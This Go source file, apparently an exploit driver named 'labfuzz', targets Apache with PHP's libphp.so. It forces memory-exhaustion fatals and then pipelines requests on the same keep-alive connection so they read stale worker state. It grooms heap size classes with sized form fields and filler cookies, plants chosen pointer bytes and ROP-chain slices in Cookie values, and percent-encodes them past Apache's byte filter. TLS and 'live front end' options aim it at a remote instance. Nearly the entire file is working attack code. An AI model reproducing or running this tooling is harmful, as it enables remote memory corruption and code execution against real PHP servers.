// Command labfuzz drives the local Apache + shipped libphp.so lab.
//
// It sends a "producer" request that leaves request-owned state behind in a
// worker, then pipelined "consumer" requests on the same keep-alive
// connection so they hit the same worker. Under prefork one connection maps
// to one worker, so pairing is deterministic.
package main

import (
	"bufio"
	"crypto/sha256"
	"crypto/tls"
	"encoding/hex"
	"flag"
	"fmt"
	"io"
	"net"
	"net/http"
	"os"
	"strings"
	"time"
)

var (
	host        = flag.String("host", "127.0.0.1:8137", "host:port")
	mode        = flag.String("mode", "urlenc", "urlenc|multipart|progress|fields|raw")
	size        = flag.Int64("size", 1<<30+16_000_000, "total body size in bytes")
	repeat      = flag.Int("repeat", 1, "how many producer/consumer pairs to run")
	pairs       = flag.Int("pairs", 1, "producer+consumer sets per connection")
	consumers   = flag.Int("consumers", 3, "consumer requests after the producer")
	progName    = flag.String("progname", "NC3PROGRESS", "upload-progress field name")
	progVal     = flag.String("progval", "NC3TASK", "upload-progress field value")
	sess        = flag.String("sess", "labfuzz", "PHPSESSID value")
	groom       = flag.Int("groom", 0, "number of small in-memory fields to allocate before the big field (mix mode)")
	groomLen    = flag.Int("groomlen", 63, "length of each groom field value; 63 lands in the 64-byte bucket")
	groomChar   = flag.String("groomchar", "A", "filler byte repeated in each groom field value")
	ckGroom     = flag.Int("ckgroom", 0, "number of filler cookie pairs sent before PHPSESSID")
	ckLen       = flag.Int("cklen", 28, "length of each filler cookie value; 24-31 lands in the 56-byte bucket")
	ckChar      = flag.String("ckchar", "C", "filler byte repeated in each filler cookie value")
	ckName      = flag.String("ckname", "k", "name prefix for filler cookie pairs")
	ckSessFirst = flag.Bool("cksessfirst", false, "send PHPSESSID before the filler pairs: the live front end is a Go proxy that routes on the first cookie pair")
	ckTail      = flag.String("cktail", "", "hex bytes written as the tail of the last filler cookie value")
	ckHead      = flag.String("ckhead", "", "hex bytes written as the head of the last filler cookie value")
	ckBytes     = flag.String("ckbytes", "", "hex bytes written as the head of every filler cookie value")
	ckSeq       = flag.String("ckseq", "", "hex bytes sliced across consecutive filler cookie values, cklen bytes each (a whole ROP chain in one Cookie)")
	ckURL       = flag.Bool("ckurl", false, "percent-encode the filler cookie values on the wire so Apache accepts bytes outside its Cookie byte set")
	ckMid       = flag.String("ckmid", "", "hex bytes written at offset 8 of every filler cookie value")
	ckPhase     = flag.Int("ckphase", -1, "length of one extra cookie pair sent before the fillers; shifts the filler stream's 56-byte phase")
	ckPhaseCh   = flag.String("ckphasechar", "P", "filler byte for the -ckphase pair")
	partLen     = flag.Int64("partlen", 0, "multipart file part size (0 = whole body)")
	chunked     = flag.Bool("chunked", false, "send the producer body with Transfer-Encoding: chunked")
	useTLS      = flag.Bool("tls", false, "wrap the connection in TLS (for the remote instance)")
	cmode       = flag.String("cmode", "get", "consumer mode: get|progress|multipart")
	delim       = flag.String("delim", "x", "filler character")
	path        = flag.String("path", "/", "request path")
	cpath       = flag.String("cpath", "", "consumer path (default: same as -path)")
	timeout     = flag.Duration("timeout", 120*time.Second, "per-connection timeout")
	dumpDir     = flag.String("dump", "", "write each response body to this directory")
	seq         int
)

// dial connects, optionally wrapping the socket in TLS for the remote instance.
func dial() (net.Conn, error) {
	d := net.Dialer{Timeout: 10 * time.Second}
	c, err := d.Dial("tcp", *host)
	if err != nil {
		return nil, err
	}
	if !*useTLS {
		return c, nil
	}
	name := *host
	if i := strings.LastIndexByte(name, ':'); i > 0 {
		name = name[:i]
	}
	tc := tls.Client(c, &tls.Config{ServerName: name, InsecureSkipVerify: true})
	if err := tc.Handshake(); err != nil {
		c.Close()
		return nil, err
	}
	return tc, nil
}

// postReader sends one request and reads one response, reusing conn.
func postReader(c net.Conn, br *bufio.Reader, req string, body []byte) (int, int, string, error) {
	if _, err := io.WriteString(c, req); err != nil {
		return 0, 0, "", err
	}
	if *chunked && len(body) > 0 {
		// One chunk holding the whole body, then the terminating zero chunk.
		if _, err := fmt.Fprintf(c, "%x\r\n", len(body)); err != nil {
			return 0, 0, "", err
		}
	}
	if len(body) > 0 {
		if _, err := c.Write(body); err != nil {
			return 0, 0, "", err
		}
		if *chunked {
			if _, err := io.WriteString(c, "\r\n0\r\n\r\n"); err != nil {
				return 0, 0, "", err
			}
		}
	}
	resp, err := http.ReadResponse(br, nil)
	if err != nil {
		return 0, 0, "", err
	}
	data, err := io.ReadAll(resp.Body)
	resp.Body.Close()
	if *dumpDir != "" {
		// A mode-B response is precisely the truncated one: the handler we called printed
		// with php_printf and then died, so keep the partial body instead of only the
		// complete ones. The header block says which layer answered, because the instance
		// has a Go reverse proxy in front of Apache and the two write different error pages.
		seq++
		name := fmt.Sprintf("%s/%03d-%d-%d.html", *dumpDir, seq, resp.StatusCode, len(data))
		_ = os.WriteFile(name, data, 0o644)
		hname := strings.TrimSuffix(name, ".html") + ".hdr"
		hdr := "HTTP/1.1 " + resp.Status + "\r\n"
		for k, vs := range resp.Header {
			for _, v := range vs {
				hdr += k + ": " + v + "\r\n"
			}
		}
		_ = os.WriteFile(hname, []byte(hdr), 0o644)
	}
	if err != nil {
		return resp.StatusCode, len(data), "", err
	}
	sum := sha256.Sum256(data)
	return resp.StatusCode, len(data), hex.EncodeToString(sum[:8]), nil
}

// cookieHeader builds the Cookie header: optional filler pairs first, then the
// session id. Each pair's name and value is estrndup'd by php_default_treat_data,
// so their lengths choose which allocator bin is refilled with request bytes just
// before the fatal _zend_new_array_0 that pops it.
func cookieHeader() string {
	var b strings.Builder
	if *ckPhase >= 0 {
		fmt.Fprintf(&b, "p0=%s", strings.Repeat(*ckPhaseCh, *ckPhase))
		if *ckGroom > 0 {
			b.WriteString("; ")
		}
	}
	for i := 0; i < *ckGroom; i++ {
		if i > 0 {
			b.WriteString("; ")
		}
		val := strings.Repeat(*ckChar, *ckLen)
		// A filler value whose length matches a bucket holds the pointer the
		// allocator reads as the next free chunk when the chunk is reused.
		// -ckbytes tags every filler value the same way so a corrupted next-head
		// pointer can be attributed to the groom region; -ckhead still only
		// touches the last pair.
		// -ckseq slices one long byte string across consecutive filler values, so a
		// whole ROP chain rides in a single Cookie header: filler i carries
		// ckseq[i*cklen : (i+1)*cklen]. It replaces -ckbytes when both are given.
		if *ckSeq != "" {
			s, err := hex.DecodeString(*ckSeq)
			if err != nil {
				fmt.Fprintf(os.Stderr, "bad -ckseq %q: %v\n", *ckSeq, err)
				os.Exit(2)
			}
			lo := i * *ckLen
			if lo < len(s) {
				hi := lo + *ckLen
				if hi > len(s) {
					hi = len(s)
				}
				val = string(s[lo:hi]) + strings.Repeat(*ckChar, *ckLen-(hi-lo))
			}
		} else if *ckBytes != "" {
			if h, err := hex.DecodeString(*ckBytes); err == nil && len(h) <= len(val) {
				val = string(h) + val[len(h):]
			} else if err != nil {
				fmt.Fprintf(os.Stderr, "bad -ckbytes %q: %v\n", *ckBytes, err)
				os.Exit(2)
			}
		}
		if i == *ckGroom-1 && *ckHead != "" {
			if h, err := hex.DecodeString(*ckHead); err == nil && len(h) <= len(val) {
				val = string(h) + val[len(h):]
			} else if err != nil {
				fmt.Fprintf(os.Stderr, "bad -ckhead %q: %v\n", *ckHead, err)
				os.Exit(2)
			}
		}
		if *ckMid != "" {
			if m, err := hex.DecodeString(*ckMid); err == nil && 8+len(m) <= len(val) {
				val = val[:8] + string(m) + val[8+len(m):]
			} else if err != nil {
				fmt.Fprintf(os.Stderr, "bad -ckmid %q: %v\n", *ckMid, err)
				os.Exit(2)
			}
		}
		if i == *ckGroom-1 && *ckTail != "" {
			if t, err := hex.DecodeString(*ckTail); err == nil && len(t) <= len(val) {
				val = val[:len(val)-len(t)] + string(t)
			} else if err != nil {
				fmt.Fprintf(os.Stderr, "bad -cktail %q: %v\n", *ckTail, err)
				os.Exit(2)
			}
		}
		fmt.Fprintf(&b, "%s%d=%s", *ckName, i, cookieVal(val))
	}
	sp := "PHPSESSID=" + *sess
	if *ckSessFirst {
		// The live front end is a Go reverse proxy that routes on the first cookie pair,
		// so anything the fillers carry has to sit behind the session id.
		if b.Len() > 0 {
			return sp + "; " + b.String()
		}
		return sp
	}
	if b.Len() > 0 {
		b.WriteString("; ")
	}
	b.WriteString(sp)
	return b.String()
}

// cookieVal puts one cookie value on the wire. Apache only accepts a limited byte set in a
// Cookie header value, and a raw chain byte outside that set makes it answer its own 400
// page before PHP runs. PHP url-decodes every cookie value, so -ckurl keeps the decoded
// length (and therefore the allocator bucket) at -cklen bytes while the wire bytes all stay
// in the accepted set.
func cookieVal(val string) string {
	if !*ckURL {
		return val
	}
	var sb strings.Builder
	for i := 0; i < len(val); i++ {
		c := val[i]
		if (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') || (c >= '0' && c <= '9') ||
			c == '-' || c == '.' || c == '_' || c == '~' {
			sb.WriteByte(c)
			continue
		}
		fmt.Fprintf(&sb, "%%%02X", c)
	}
	return sb.String()
}

func postReq(clen int64, ctype string) string {
	h := fmt.Sprintf("POST %s HTTP/1.1\r\nHost: lab\r\nContent-Type: %s\r\n", *path, ctype)
	if *chunked {
		h += "Transfer-Encoding: chunked\r\n"
	} else {
		h += fmt.Sprintf("Content-Length: %d\r\n", clen)
	}
	return h + fmt.Sprintf("Cookie: %s\r\nConnection: keep-alive\r\n\r\n", cookieHeader())
}

func getReq() string {
	p := *path
	if *cpath != "" {
		p = *cpath
	}
	return fmt.Sprintf("GET %s HTTP/1.1\r\nHost: lab\r\nCookie: %s\r\n"+
		"Connection: keep-alive\r\n\r\n", p, cookieHeader())
}

// consumerReq builds the follow-up request that reads stale worker globals.
// The session upload-progress consumer is multipart and needs no INI config.
func consumerReq() (string, []byte) {
	if *cmode == "get" {
		return getReq(), nil
	}
	boundary := "labfuzzconsumer"
	var b strings.Builder
	b.WriteString("--" + boundary + "\r\nContent-Disposition: form-data; name=\"" +
		*progName + "\"\r\n\r\n" + *progVal + "\r\n")
	if *cmode == "multipart" {
		b.WriteString("--" + boundary + "\r\nContent-Disposition: form-data; name=\"f\"; filename=\"x.txt\"\r\n" +
			"Content-Type: text/plain\r\n\r\n")
		b.WriteString(strings.Repeat(*delim, 64))
		b.WriteString("\r\n")
	}
	b.WriteString("--" + boundary + "--\r\n")
	body := []byte(b.String())
	return postReq(int64(len(body)), "multipart/form-data; boundary="+boundary), body
}

func pad(n int64) []byte {
	b := make([]byte, n)
	pad := []byte(*delim)[0]
	for i := range b {
		b[i] = pad
	}
	return b
}

// buildBody returns the body bytes and content type for one producer.
func buildBody() ([]byte, string) {
	switch *mode {
	case "mix":
		// Publishes session upload-progress state (multipart startup) and then
		// exhausts memory with an in-memory field, so the fatal lands after the
		// state is published. The groom fields are allocated between them so a
		// chosen size class is filled with request bytes before the fatal.
		boundary := "labfuzzmix"
		var g strings.Builder
		for i := 0; i < *groom; i++ {
			fmt.Fprintf(&g, "--%s\r\nContent-Disposition: form-data; name=\"g%d\"\r\n\r\n%s\r\n",
				boundary, i, strings.Repeat(*groomChar, *groomLen))
		}
		prefix := "--" + boundary + "\r\nContent-Disposition: form-data; name=\"" + *progName +
			"\"\r\n\r\n" + *progVal + "\r\n" + g.String() +
			"--" + boundary + "\r\nContent-Disposition: form-data; name=\"big\"\r\n\r\n"
		tail := "\r\n--" + boundary + "--\r\n"
		part := *size - int64(len(prefix)) - int64(len(tail))
		if part < 0 {
			part = 0
		}
		body := append([]byte(prefix), pad(part)...)
		return append(body, tail...), "multipart/form-data; boundary=" + boundary
	case "multipart", "progress":
		boundary := "labfuzzboundary"
		head := "--" + boundary + "\r\nContent-Disposition: form-data; name=\"f\"; filename=\"x.txt\"\r\nContent-Type: text/plain\r\n\r\n"
		tail := "\r\n--" + boundary + "--\r\n"
		var prefix string
		if *mode == "progress" {
			prefix = "--" + boundary + "\r\nContent-Disposition: form-data; name=\"" + *progName +
				"\"\r\n\r\n" + *progVal + "\r\n"
		}
		part := int64(*partLen)
		if part == 0 {
			part = *size - int64(len(head)) - int64(len(tail)) - int64(len(prefix))
		}
		if part < 0 {
			part = 0
		}
		body := append([]byte(prefix+head), pad(part)...)
		return append(body, tail...), "multipart/form-data; boundary=" + boundary
	case "fields":
		var b strings.Builder
		n := 0
		for int64(b.Len()) < *size {
			fmt.Fprintf(&b, "f%d=%s&", n, strings.Repeat(*delim, 64))
			n++
		}
		body := []byte(strings.TrimSuffix(b.String(), "&"))
		return body[:minInt64(int64(len(body)), *size)], "application/x-www-form-urlencoded"
	default: // urlenc
		head := "f="
		body := append([]byte(head), pad(*size-int64(len(head)))...)
		return body, "application/x-www-form-urlencoded"
	}
}

func minInt64(a, b int64) int64 {
	if a < b {
		return a
	}
	return b
}

// link keeps one connection with its buffered reader. A worker that dies mid-request takes
// the connection with it, so send re-dials and gives the request one more try before giving
// up: without that, a whole candidate is lost just because the producer wrote a 1 GiB body
// into a socket whose worker had already crashed.
type link struct {
	c  net.Conn
	br *bufio.Reader
}

func (l *link) reset() error {
	if l.c != nil {
		l.c.Close()
		l.c = nil
	}
	c, err := dial()
	if err != nil {
		return err
	}
	c.SetDeadline(time.Now().Add(*timeout))
	l.c = c
	l.br = bufio.NewReader(c)
	return nil
}

func (l *link) send(req string, body []byte) (int, int, string, bool, error) {
	retried := false
	if l.c == nil {
		if err := l.reset(); err != nil {
			return 0, 0, "", false, err
		}
	}
	st, n, sh, err := postReader(l.c, l.br, req, body)
	if err == nil {
		return st, n, sh, false, nil
	}
	// The worker died with our request in flight: that is the free-list corruption showing,
	// so the retry has to say it happened even though it then succeeds on a fresh worker.
	retried = true
	if rerr := l.reset(); rerr != nil {
		return 0, 0, "", retried, rerr
	}
	st, n, sh, err = postReader(l.c, l.br, req, body)
	return st, n, sh, retried, err
}

func main() {
	flag.Parse()
	body, ctype := buildBody()
	for r := 0; r < *repeat; r++ {
		l := &link{}
		for p := 0; p < *pairs; p++ {
			st, n, sh, retry, err := l.send(postReq(int64(len(body)), ctype), body)
			*chunked = false // consumers are small and use Content-Length
			if err != nil {
				fmt.Printf("rep=%d size=%d prod ERR %v\n", r, len(body), err)
			} else {
				fmt.Printf("rep=%d size=%d prod%s %d %d %s", r, len(body), tag(retry), st, n, sh)
			}
			for i := 0; i < *consumers; i++ {
				crReq, crBody := consumerReq()
				cst, cn, csh, cretry, cerr := l.send(crReq, crBody)
				if cerr != nil {
					fmt.Printf(" | c%d ERR %v\n", i, cerr)
					break
				}
				fmt.Printf(" | c%d%s %d %d %s", i, tag(cretry), cst, cn, csh)
			}
			fmt.Println()
		}
		if l.c != nil {
			l.c.Close()
		}
	}
}

// tag marks a request that had to be sent twice because its worker died mid-request.
func tag(retried bool) string {
	if retried {
		return "*"
	}
	return ""
}
